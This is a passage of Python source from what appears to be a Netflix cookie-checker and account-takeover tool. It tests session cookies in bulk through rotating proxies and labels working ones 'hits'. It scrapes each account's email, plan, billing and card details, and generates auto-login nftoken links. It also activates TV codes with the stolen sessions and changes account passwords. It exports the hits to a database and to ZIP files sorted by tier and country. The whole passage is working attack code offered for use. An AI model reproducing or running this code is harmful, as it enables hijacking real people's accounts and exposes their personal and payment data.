            "variables": {"scope": "WEBVIEW_MOBILE_STREAMING"},
            "extensions": {
                "persistedQuery": {
                    "version": 102,
                    "id": "76e97129-f4b5-41a0-a73c-12e674896849",
                }
            },
        }
        headers = {
            "User-Agent": "com.netflix.mediaclient/63884 (Linux; U; Android 13)",
            "Accept": "application/json",
        }
        r = s.post(
            NFT_URL_ANDROID,
            json=payload,
            headers=headers,
            timeout=10,
            verify=False,
            proxies=proxies,
        )
        if r.status_code == 200:
            token = r.json().get("data", {}).get("createAutoLoginToken")
            if token:
                return {
                    "success": True,
                    "token": token,
                    "pc_url": f"https://www.netflix.com/account?nftoken={token}",
                    "mobile_url": f"https://www.netflix.com/unsupported?nftoken={token}",
                }
    except Exception:
        pass
    return {"success": False, "error": "Android endpoint failed"}


def generate_nftoken(cookies: dict, proxy: Optional[str] = None) -> dict:
    res = generate_nftoken_ios(cookies, proxy)
    if res.get("success"):
        return res
    res = generate_nftoken_android(cookies, proxy)
    if res.get("success"):
        return res
    return {
        "success": False,
        "error": "Token endpoints failed",
        "pc_url": "https://www.netflix.com/login",
        "mobile_url": "https://www.netflix.com/login",
    }


# ============================================================
# ==================== CHECK LOGIC ===========================
# ============================================================

def check_cookie_logic(
    cookie_text: str, proxy: Optional[str] = None
) -> CheckResult:
    cookie_text = cookie_text.strip()
    combo = parse_combo_line(cookie_text)
    if combo:
        cookies = combo.pop("cookies")
        file_meta = combo
    else:
        file_meta = {}
        cookies = auto_parse_cookies(cookie_text)

    clean_cookie_str = format_clean_cookie(cookie_text)

    if not cookies:
        return CheckResult(
            status="INVALID", msg="No cookies found", cookie=clean_cookie_str
        )
    if not any(k in cookies for k in _SESSION_KEYS):
        return CheckResult(
            status="INVALID",
            msg="No session cookies",
            cookie=clean_cookie_str,
        )

    proxies = parse_proxy(proxy) if proxy else None
    session = get_session()
    session.cookies.clear()
    for k, v in cookies.items():
        _set_cookie_safe(session, k, v)

    url = "https://www.netflix.com/account/membership"
    try:
        if HAS_CURL:
            r = session.get(
                url,
                timeout=(CONNECT_TIMEOUT, READ_TIMEOUT),
                proxies=proxies,
                verify=False,
            )
        else:
            r = session.get(
                url,
                timeout=(CONNECT_TIMEOUT, READ_TIMEOUT),
                allow_redirects=True,
                proxies=proxies,
                verify=False,
            )
    except Exception as e:
        return CheckResult(
            status="ERROR",
            msg=f"Network: {type(e).__name__}",
            cookie=clean_cookie_str,
            proxy_used=proxy or "",
        )

    if r.status_code in (403, 407, 429):
        return CheckResult(
            status="BLOCKED",
            msg=f"HTTP {r.status_code}",
            cookie=clean_cookie_str,
            proxy_used=proxy or "",
        )
    if r.status_code != 200:
        return CheckResult(
            status="ERROR",
            msg=f"HTTP {r.status_code}",
            cookie=clean_cookie_str,
            proxy_used=proxy or "",
        )
    if "login" in r.url.lower():
        return CheckResult(
            status="EXPIRED",
            msg="Dead Cookie",
            cookie=clean_cookie_str,
            proxy_used=proxy or "",
        )

    html_text = r.text
    userinfo = _extract_userinfo(html_text)
    ms_status = (userinfo.get("membershipStatus") or "").upper()

    final_status = "HIT"
    if ms_status in (
        "FORMER_MEMBER",
        "NEVER_MEMBER",
        "VOLUNTARILY_CANCELLED",
        "CANCELLED",
    ):
        final_status = "FREE"
    elif ms_status in (
        "ON_HOLD",
        "PAYMENT_HOLD",
        "PAYMENT_DUE",
        "SUSPENDED",
    ):
        final_status = "ON_HOLD"

    plan_info = _extract_member_plan(html_text)
    growth_info = _extract_growth_account(html_text)
    growth_hold = _extract_growth_hold(html_text)
    pay_info = _extract_payment_info(html_text)

    plan_name = (
        plan_info.get("plan_name")
        or growth_info.get("plan_name")
        or "UNKNOWN"
    )
    quality = plan_info.get("quality") or "N/A"
    max_streams = plan_info.get("max_streams") or "N/A"

    if growth_info.get("canonical_plan"):
        canon = growth_info["canonical_plan"]
        plan_name = canon["name"]
        quality = quality or canon["quality"]
        max_streams = max_streams or str(canon["streams"])
    else:
        pl = plan_name.lower()
        for k, v in PLAN_MAP.items():
            if k in pl:
                plan_name = v["name"]
                break

    extra_members = plan_info.get("num_extra_members", 0)

    is_4k = (
        "4K" in quality
        or "UHD" in quality
        or "PREMIUM" in plan_name.upper()
    )
    has_extra = extra_members > 0
    if is_4k:
        tier = "ULTRA_PREMIUM" if has_extra else "PREMIUM"
    elif "STANDARD" in plan_name.upper() or "1080" in quality:
        tier = "STANDARD"
    else:
        tier = "BASIC"

    is_on_hold = plan_info.get("is_on_hold") or growth_hold.get("is_on_hold")
    if is_on_hold and final_status == "HIT":
        final_status = "ON_HOLD"

    email = (
        userinfo.get("emailAddress")
        or file_meta.get("email")
        or "Hidden"
    )
    cc = (
        userinfo.get("countryOfSignup")
        or file_meta.get("country")
        or "XX"
    ).upper()
    country_full = COUNTRY_NAMES.get(cc, cc)
    since = (
        userinfo.get("memberSince")
        or growth_info.get("member_since")
        or "Unknown"
    )
    nextbill = (
        plan_info.get("next_billing")
        or growth_info.get("next_billing")
        or "Unknown"
    )
    price = plan_info.get("price") or "Unknown"

    pnames, pcount = _extract_profiles_list(html_text)

    verified = str(
        userinfo.get(
            "emailVerified",
            userinfo.get(
                "isEmailVerified", userinfo.get("verified", "false")
            ),
        )
    ).lower()
    if verified not in ("true", "false"):
        verified = "true" if verified in ("1", "yes") else "false"

    nft_res = generate_nftoken(cookies, proxy)
    if not nft_res.get("success"):
        m_tok = re.search(r'"nftoken"\s*:\s*"([^"]+)"', html_text)
        if not m_tok:
            m_tok = re.search(r"[?&]nftoken=([A-Za-z0-9_\-\.]+)", html_text)
        if m_tok:
            tok_val = m_tok.group(1)
            nft_res = {
                "success": True,
                "token": tok_val,
                "pc_url": f"https://www.netflix.com/account?nftoken={tok_val}",
                "mobile_url": f"https://www.netflix.com/unsupported?nftoken={tok_val}",
            }

    pc_url = nft_res.get("pc_url") or "https://www.netflix.com/login"
    mobile_url = nft_res.get("mobile_url") or "https://www.netflix.com/login"

    return CheckResult(
        status=final_status,
        msg=final_status,
        email=email,
        plan=plan_name,
        tier=tier,
        country_code=cc,
        country_name=country_full,
        next_billing=nextbill,
        price=price,
        card_display=pay_info.get("payment", "N/A"),
        profiles=pcount,
        profile_names=", ".join(pnames),
        profile_name=pnames[0] if pnames else "N/A",
        member_since=since,
        video_quality=quality,
        screens=max_streams,
        member_status=ms_status or "CURRENT_MEMBER",
        login_url=pc_url,
        mobile_login_url=mobile_url,
        nftoken=nft_res.get("token", "N/A"),
        cookie=clean_cookie_str,
        proxy_used=proxy or "",
        attempts=1,
        extra_members=extra_members,
        verified=verified,
        issues=[],
    )


def check_with_retry(
    cookie_text: str,
    proxy_pool: ProxyPool,
    retry_count: int,
    stop_flag: threading.Event,
) -> CheckResult:
    last = CheckResult(
        status="ERROR",
        msg="Exhausted retries",
        cookie=format_clean_cookie(cookie_text),
    )
    for attempt in range(1, retry_count + 1):
        if stop_flag.is_set():
            break
        proxy = proxy_pool.get() if proxy_pool.has else None
        try:
            result = check_cookie_logic(cookie_text, proxy=proxy)
        except Exception as e:
            result = CheckResult(
                status="ERROR",
                msg=str(e),
                cookie=format_clean_cookie(cookie_text),
            )
        result.attempts = attempt
        if result.status in (
            "HIT",
            "ON_HOLD",
            "FREE",
            "EXPIRED",
            "INVALID",
        ):
            return result
        if result.status == "BLOCKED":
            if proxy:
                proxy_pool.kill(proxy)
            continue
        if result.status == "ERROR":
            if proxy:
                proxy_pool.mark_failed(proxy)
            continue
        last = result
    return last


# ============================================================
# ==================== TV ACTIVATION =========================
# ============================================================

def tv_activate(
    cookies_list,
    code,
    proxy_pool=None,
    stop_flag=None,
    progress_cb=None,
):
    code = re.sub(r"\D", "", (code or "").strip())[:12]
    if not code:
        return False, "TV code must contain numbers.", None

    last_error = "Unknown failure"

    for i, (email, cookie) in enumerate(cookies_list):
        if stop_flag and stop_flag.is_set():
            return False, "Stopped by user.", None
        if progress_cb:
            try:
                progress_cb(i, len(cookies_list), email)
            except Exception:
                pass

        cookies = auto_parse_cookies(cookie)
        if not cookies:
            continue

        proxy = proxy_pool.get() if (proxy_pool and proxy_pool.has) else None
        proxies = parse_proxy(proxy) if proxy else None

        try:
            s = requests.Session()
            s.trust_env = False
            s.headers.update(BROWSER_HEADERS)
            if proxies:
                s.proxies = proxies
            for k, v in cookies.items():
                _set_cookie_safe(s, k, v)

            csrf = ""
            try:
                r = s.get(
                    "https://www.netflix.com/account/tv/activate",
                    timeout=15,
                    verify=False,
                )
                if r.status_code == 200:
                    for pat in (
                        r'<meta\s+name="csrf-token"\s+content="([^"]+)"',
                        r'"csrfToken"\s*:\s*"([^"]+)"',
                        r'"csrf"\s*:\s*\{\s*"value"\s*:\s*"([^"]+)"',
                        r'name="csrf"\s+value="([^"]+)"',
                    ):
                        m = re.search(pat, r.text, re.IGNORECASE)
                        if m:
                            csrf = m.group(1)
                            break
            except Exception:
                pass

            common_headers = {
                "X-Requested-With": "XMLHttpRequest",
                "Referer": "https://www.netflix.com/account/tv/activate",
                "Origin": "https://www.netflix.com",
                "Accept": "application/json, text/javascript, */*; q=0.01",
            }

            attempts = [
                (
                    "https://www.netflix.com/account/tv/activate",
                    {"code": code, "tvCode": code, "csrf": csrf},
                    "form",
                ),
                (
                    "https://www.netflix.com/tv8",
                    {"code": code, "csrf": csrf},
                    "form",
                ),
                (
                    "https://www.netflix.com/account/tv/activate",
                    {"code": code, "tvCode": code},
                    "json",
                ),
            ]

            cookie_blocked = False
            for url, payload, mode in attempts:
                try:
                    if mode == "json":
                        r = s.post(
                            url,
                            json=payload,
                            headers=common_headers,
                            timeout=15,
                            verify=False,
                        )
                    else:
                        r = s.post(
                            url,
                            data=payload,
                            headers=common_headers,
                            timeout=15,
                            verify=False,
                        )
                    txt = r.text.lower()

                    if any(
                        p in txt
                        for p in (
                            '"success":true',
                            '"isactivated":true',
                            '"activated":true',
                            "successfully activated",
                            "tv code has been",
                            "code has been activated",
                            "you can now stream",
                        )
                    ):
                        if (
                            "invalid" not in txt
                            and "expired" not in txt
                            and '"error"' not in txt[:300]
                        ):
                            return (
                                True,
                                f"TV Code {code} activated with {email}!",
                                email,
                            )

                    if any(
                        k in txt
                        for k in (
                            "invalid",
                            "expired",
                            "not found",
                            "incorrect",
                        )
                    ):
                        last_error = "Invalid or expired TV code"
                        break

                    if any(
                        k in txt
                        for k in (
                            "sign in",
                            "login required",
                            "unauthorized",
                            "must be logged in",
                        )
                    ):
                        last_error = "Cookie lacks TV activation permission"
                        cookie_blocked = True
                        break

                    if r.status_code == 200:
                        snippet = re.sub(
                            r"\s+", " ", r.text[:200]
                        ).strip()
                        last_error = (
                            f"No success marker. Response: {snippet}"
                        )
                except Exception as e:
                    last_error = f"{type(e).__name__}: {e}"
                    continue

            if cookie_blocked:
                continue
        except Exception as e:
            last_error = f"{type(e).__name__}: {e}"
            if proxy and proxy_pool:
                proxy_pool.mark_failed(proxy)
            continue

    return False, f"TV activation failed → {last_error}", None


# ============================================================
# ==================== PASSWORD CHANGER ======================
# ============================================================

def change_password(netflix_id, old_pw, new_pw, proxy=None):
    proxies = parse_proxy(proxy) if proxy else None
    try:
        s = requests.Session()
        s.trust_env = False
        s.headers.update(BROWSER_HEADERS)
        if proxies:
            s.proxies = proxies
        _set_cookie_safe(s, "NetflixId", netflix_id)

        s.get(
            "https://www.netflix.com/account/security",
            timeout=15,
            verify=False,
        )
        payload = {"currentPassword": old_pw, "newPassword": new_pw}
        res = s.post(
            "https://www.netflix.com/account/changePassword",
            json=payload,
            timeout=15,
            verify=False,
        )
        if res.status_code == 200:
            data = res.json()
            if data.get("success") or "success" in res.text.lower():
                return True, "Password changed successfully!"
            return False, data.get(
                "error", "Unknown error (check old password)"
            )
        return (
            False,
            f"HTTP {res.status_code}: Old password might be wrong or API changed.",
        )
    except Exception as e:
        return False, f"Error: {e}"


# ============================================================
# ==================== DATABASE ==============================
# ============================================================

_HITS_SCHEMA = [
    ("email", "TEXT PRIMARY KEY"),
    ("status", "TEXT"),
    ("tier", "TEXT"),
    ("country", "TEXT"),
    ("country_name", "TEXT"),
    ("plan", "TEXT"),
    ("price", "TEXT"),
    ("next_billing", "TEXT"),
    ("card_display", "TEXT"),
    ("profiles", "INTEGER"),
    ("profile_names", "TEXT"),
    ("profile_name", "TEXT"),
    ("member_since", "TEXT"),
    ("video_quality", "TEXT"),
    ("screens", "TEXT"),
    ("member_status", "TEXT"),
    ("login_url", "TEXT"),
    ("mobile_login_url", "TEXT"),
    ("nftoken", "TEXT"),
    ("cookie", "TEXT"),
    ("extra_members", "INTEGER"),
    ("verified", "TEXT"),
    ("timestamp", "TEXT"),
]

_HITS_COLS = [name for name, _ in _HITS_SCHEMA]


def init_db(db_path="netflix_hits.db"):
    conn = sqlite3.connect(db_path)
    try:
        cols = ", ".join(f"{n} {t}" for n, t in _HITS_SCHEMA)
        conn.execute(f"CREATE TABLE IF NOT EXISTS hits ({cols})")
        existing = {r[1] for r in conn.execute("PRAGMA table_info(hits)")}
        for name, typ in _HITS_SCHEMA:
            if name not in existing:
                try:
                    base_type = typ.split("PRIMARY KEY")[0].strip()
                    conn.execute(
                        f"ALTER TABLE hits ADD COLUMN {name} {base_type}"
                    )
                except Exception:
                    pass
        conn.commit()
    finally:
        conn.close()


def save_hit_db(r: CheckResult, db_path="netflix_hits.db"):
    if r.status not in ("HIT", "ON_HOLD", "FREE"):
        return
    try:
        conn = sqlite3.connect(db_path)
        placeholders = ",".join("?" * len(_HITS_COLS))
        conn.execute(
            f"INSERT OR REPLACE INTO hits ({','.join(_HITS_COLS)}) VALUES ({placeholders})",
            (
                r.email,
                r.status,
                r.tier,
                r.country_code,
                r.country_name,
                r.plan,
                r.price,
                r.next_billing,
                r.card_display,
                r.profiles,
                r.profile_names,
                getattr(r, "profile_name", "N/A"),
                r.member_since,
                r.video_quality,
                r.screens,
                r.member_status,
                r.login_url,
                getattr(r, "mobile_login_url", "N/A"),
                r.nftoken,
                r.cookie,
                r.extra_members,
                getattr(r, "verified", "false"),
                datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            ),
        )
        conn.commit()
        conn.close()
    except Exception:
        pass


# ============================================================
# ==================== EXPORT ================================
# ============================================================

def build_hits_zip(hits) -> io.BytesIO:
    zb = io.BytesIO()
    all_lines = []
    struct = defaultdict(lambda: defaultdict(list))

    for r in hits:
        struct[r.tier or "OTHER"][(r.country_code or "XX").upper()].append(r)
        all_lines.append(
            f"Email: {r.email}\n"
            f"Plan: {r.plan}\n"
            f"Status: {r.status}\n"
            f"Tier: {r.tier}\n"
            f"Country: {r.country_code} - {r.country_name}\n"
            f"Price: {r.price}\n"
            f"Next billing: {r.next_billing}\n"
            f"Quality: {r.video_quality}\n"
            f"Screens: {r.screens}\n"
            f"Profiles: {r.profiles} ({r.profile_names})\n"
            f"Member since: {r.member_since}\n"
            f"Verified: {getattr(r, 'verified', 'false')}\n"
            f"Cookie: {r.cookie}\n"
            f"PC Login: {r.login_url}\n"
            f"Phone Login: {getattr(r, 'mobile_login_url', 'N/A')}"
        )

    with zipfile.ZipFile(zb, "w", zipfile.ZIP_DEFLATED) as z:
        if all_lines:
            z.writestr(
                "Hits_Netflix.txt",
                "\n\n".join(all_lines).encode("utf-8", "replace"),
            )
        for tier, countries in struct.items():
            for cc, group in countries.items():
                txt = "\n\n".join(
                    f"Email: {r.email}\n"
                    f"Plan: {r.plan}\n"
                    f"Status: {r.status}\n"
                    f"Country: {r.country_code} - {r.country_name}\n"
                    f"Price: {r.price}\n"
                    f"Next billing: {r.next_billing}\n"
                    f"Quality: {r.video_quality}\n"
                    f"Screens: {r.screens}\n"
                    f"Profiles: {r.profiles} ({r.profile_names})\n"
                    f"Member since: {r.member_since}\n"
                    f"Verified: {getattr(r, 'verified', 'false')}\n"
                    f"Cookie: {r.cookie}\n"
                    f"PC Login: {r.login_url}\n"
                    f"Phone Login: {getattr(r, 'mobile_login_url', 'N/A')}"
                    for r in group
                )
                z.writestr(
                    f"{tier}/{cc}.txt", txt.encode("utf-8", "replace")
                )
    zb.seek(0)
    return zb
